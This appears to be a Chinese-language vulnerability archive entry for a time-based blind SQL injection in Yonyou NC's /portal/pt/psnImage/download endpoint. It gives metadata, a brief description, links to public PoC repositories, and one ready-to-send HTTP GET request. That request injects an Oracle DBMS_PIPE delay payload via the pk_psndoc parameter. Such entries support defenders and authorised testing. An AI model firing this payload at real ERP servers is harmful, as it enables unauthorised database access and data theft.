---
title: 用友NC /portal/pt/psnImage/download SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,盲注
vendor: 用友
product: 用友NC
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/9z_6tNlbIvh-zVvwxPn8AVeRwQJP2VibFYPaq24Wg342_lnxcso62Y_SgNQB7mo7LLrZYlSlLzKajP8TLOcBPhuKmnIYj4emdLUkbd7-fw
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3download%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3download%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/psnimage
- https://starmap.dbappsecurity.com.cn/info/6973
- https://blog.csdn.net/coodi144/article/details/120397738
- https://mrxn.net/jswz/yonyou-nc-rmwebImage-download-pk_psndoc-sqli.html
- https://github.com/qiuluo-oss/Tiger/blob/main/README.md
- https://cn-sec.com/archives/3487344.html
---

# 用友NC /portal/pt/psnImage/download SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9z_6tNlbIvh-zVvwxPn8AVeRwQJP2VibFYPaq24Wg342_lnxcso62Y_SgNQB7mo7LLrZYlSlLzKajP8TLOcBPhuKmnIYj4emdLUkbd7-fw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,盲注
- **影响产品**：用友NC
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

用友NC是一款由用友网络科技股份有限公司开发的企业管理软件，广泛应用于企业资源计划（ERP）和财务管理等领域。用友NC的 /portal/pt/psnImage/download 接口存在SQL注入漏洞，攻击者可以通过构造恶意的SQL语句，未经授权访问数据库，获取敏感信息或对数据库进行破坏性操作。

## PoC

```http
GET /portal/pt/psnImage/download?pageId=login&pk_psndoc=1%27)%20AND%206322=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65)||CHR(79)||CHR(66)||CHR(101),5)%20AND%20(%27rASZ%27=%27rASZ HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友nc-portal-pt-psnimage-download-sql-注入漏洞.http`](../../pocs/2026/2026_用友nc-portal-pt-psnimage-download-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3download%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3download%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/psnimage
- https://starmap.dbappsecurity.com.cn/info/6973
- https://blog.csdn.net/coodi144/article/details/120397738
- https://mrxn.net/jswz/yonyou-nc-rmwebImage-download-pk_psndoc-sqli.html
- https://github.com/qiuluo-oss/Tiger/blob/main/README.md
- https://cn-sec.com/archives/3487344.html
